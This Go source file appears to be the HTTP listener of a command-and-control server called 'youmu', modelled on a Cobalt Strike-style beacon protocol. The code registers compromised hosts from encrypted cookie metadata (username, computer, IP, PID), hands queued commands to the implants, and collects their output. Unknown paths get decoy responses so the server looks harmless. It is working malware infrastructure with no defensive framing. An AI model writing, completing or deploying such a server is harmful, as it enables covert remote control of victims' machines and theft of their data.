package server

import (
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"io"
	"net/http"
	"strings"
	"sync"

	"youmu/pkg/protocol"
	"youmu/shared"
)

// ResultStore stores task results keyed by task ID.
type ResultStore struct {
	mu      sync.RWMutex
	results map[uint32]*shared.TaskResult
}

// NewResultStore creates a new result store.
func NewResultStore() *ResultStore {
	return &ResultStore{
		results: make(map[uint32]*shared.TaskResult),
	}
}

// Store saves a task result.
func (rs *ResultStore) Store(result *shared.TaskResult) {
	rs.mu.Lock()
	defer rs.mu.Unlock()
	rs.results[result.TaskID] = result
}

// Get retrieves a task result by ID.
func (rs *ResultStore) Get(taskID uint32) (*shared.TaskResult, bool) {
	rs.mu.RLock()
	defer rs.mu.RUnlock()
	r, ok := rs.results[taskID]
	return r, ok
}

// GetAll returns all results for a beacon.
func (rs *ResultStore) GetAll(beaconID uint32) []*shared.TaskResult {
	rs.mu.RLock()
	defer rs.mu.RUnlock()
	var results []*shared.TaskResult
	for _, r := range rs.results {
		if r.BeaconID == beaconID {
			results = append(results, r)
		}
	}
	return results
}

// Handler handles HTTP requests from youmu and operators.
type Handler struct {
	sessions    *SessionManager
	results     *ResultStore
	privKeyPEM  []byte
	getURI      string
	submitURI   string
	codec       *protocol.Codec
	resultChan  chan *shared.TaskResult // Channel for async result notification
}

// NewHandler creates a new HTTP handler.
func NewHandler(privKeyPEM []byte, getURI, submitURI string) *Handler {
	return &Handler{
		sessions:   NewSessionManager(),
		results:    NewResultStore(),
		privKeyPEM: privKeyPEM,
		getURI:     getURI,
		submitURI:  submitURI,
		codec:      &protocol.Codec{},
		resultChan: make(chan *shared.TaskResult, 100),
	}
}

// ServeHTTP implements http.Handler.
func (h *Handler) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	path := r.URL.Path

	switch {
	case path == h.getURI && r.Method == http.MethodGet:
		h.handleGet(w, r)
	case strings.HasPrefix(path, h.submitURI) && r.Method == http.MethodPost:
		h.handleSubmit(w, r)
	default:
		// Serve decoy content for unknown paths
		w.WriteHeader(http.StatusOK)
		fmt.Fprintf(w, "OK")
	}
}

// handleGet handles GET requests (youmu check-in / task retrieval).
//
// Flow:
//  1. First request: Cookie contains RSA-encrypted metadata → register session
//  2. Subsequent requests: Cookie contains encrypted check-in → return pending tasks
func (h *Handler) handleGet(w http.ResponseWriter, r *http.Request) {
	cookie, err := r.Cookie("session")
	if err != nil {
		// Try Authorization header as fallback
		auth := r.Header.Get("Authorization")
		if auth == "" {
			w.WriteHeader(http.StatusOK)
			return
		}
		cookie = &http.Cookie{Value: auth}
	}

	data := cookie.Value
	if data == "" {
		w.WriteHeader(http.StatusOK)
		return
	}

	// Try to decode as base64
	decoded, err := base64.StdEncoding.DecodeString(data)
	if err != nil {
		// Not base64, might be raw
		decoded = []byte(data)
	}

	// Check if this is RSA-encrypted metadata (first check-in)
	// Metadata starts with 0xBEEF after RSA decryption
	metadata, err := protocol.DecryptMetadata(data, h.privKeyPEM)
	if err == nil && metadata != nil {
		// First check-in: register session
		_ = h.sessions.Register(shared.BeaconMeta{
			AESKey:     metadata.GlobalKey,
			Charset:    metadata.CharsetANSI,
			BeaconID:   metadata.BeaconID,
			PID:        metadata.PID,
			Port:       metadata.Port,
			Flags:      uint32(metadata.Flags),
			OSMajor:    uint16(metadata.OSMajor),
			OSMinor:    uint16(metadata.OSMinor),
			OSBuild:    metadata.OSBuild,
			InternalIP: metadata.InternalIP,
			Computer:   metadata.Computer,
			Username:   metadata.Username,
			ProcessName: metadata.ProcessName,
		})

		// Derive keys for frame codec
		metadata.DeriveKeys()
		_ = protocol.NewFrameCodec(metadata.GlobalKey, metadata.GlobalKey) // Store for later use

		w.WriteHeader(http.StatusOK)
		return
	}

	// Subsequent check-in: try to decrypt as AES frame
	// The cookie contains the encrypted frame
	if len(decoded) > 0 {
		// Try to find the session by attempting to decrypt
		sessions := h.sessions.List()
		for _, sess := range sessions {
			aesKey, hmacKey := (&protocol.Metadata{GlobalKey: sess.Meta.AESKey}).DeriveKeys()
			codec := protocol.NewFrameCodec(aesKey, hmacKey)
			replyType, _, err := codec.Decode(decoded)
			if err == nil && replyType == 0 {
				// Valid check-in, touch session
				h.sessions.Touch(sess.ID)

				// Dequeue pending tasks
				tasks := h.sessions.DequeueTasks(sess.ID)
				if len(tasks) > 0 {
					// Encode tasks as response
					taskData := h.encodeTasks(tasks)
					response, err := codec.Encode(shared.CALLBACK_OUTPUT, taskData)
					if err == nil {
						w.Header().Set("Content-Type", "application/octet-stream")
						w.Write(response)
						return
					}
				}
				break
			}
		}
	}

	w.WriteHeader(http.StatusOK)
}

// handleSubmit handles POST requests (youmu result submission).
func (h *Handler) handleSubmit(w http.ResponseWriter, r *http.Request) {
	body, err := io.ReadAll(r.Body)
	if err != nil || len(body) == 0 {
		w.WriteHeader(http.StatusOK)
		return
	}

	// Try to decode and find the session
	sessions := h.sessions.List()
	for _, sess := range sessions {
		aesKey, hmacKey := (&protocol.Metadata{GlobalKey: sess.Meta.AESKey}).DeriveKeys()
		codec := protocol.NewFrameCodec(aesKey, hmacKey)
		replyType, data, err := codec.Decode(body)
		if err == nil {
			// Valid result
			result := &shared.TaskResult{
				BeaconID:     sess.ID,
				CallbackType: replyType,
				Output:       data,
			}
			h.results.Store(result)

			// Notify via channel
			select {
			case h.resultChan <- result:
			default:
			}

			w.WriteHeader(http.StatusOK)
			return
		}
	}

	w.WriteHeader(http.StatusOK)
}

// encodeTasks encodes a list of tasks into binary format.
func (h *Handler) encodeTasks(tasks []*shared.Task) []byte {
	result := make([]byte, 0)
	for _, t := range tasks {
		// [4B cmd_type][4B cmd_len][data]
		cmdTypeBytes := make([]byte, 4)
		binary.BigEndian.PutUint32(cmdTypeBytes, t.CmdType)
		result = append(result, cmdTypeBytes...)

		cmdLenBytes := make([]byte, 4)
		binary.BigEndian.PutUint32(cmdLenBytes, uint32(len(t.Args)))
		result = append(result, cmdLenBytes...)

		result = append(result, t.Args...)
	}
	return result
}

// GetSessions returns the session manager.
func (h *Handler) GetSessions() *SessionManager {
	return h.sessions
}

// GetResults returns the result store.
func (h *Handler) GetResults() *ResultStore {
	return h.results
}

// GetResultChan returns the channel for async result notification.
func (h *Handler) GetResultChan() <-chan *shared.TaskResult {
	return h.resultChan
}
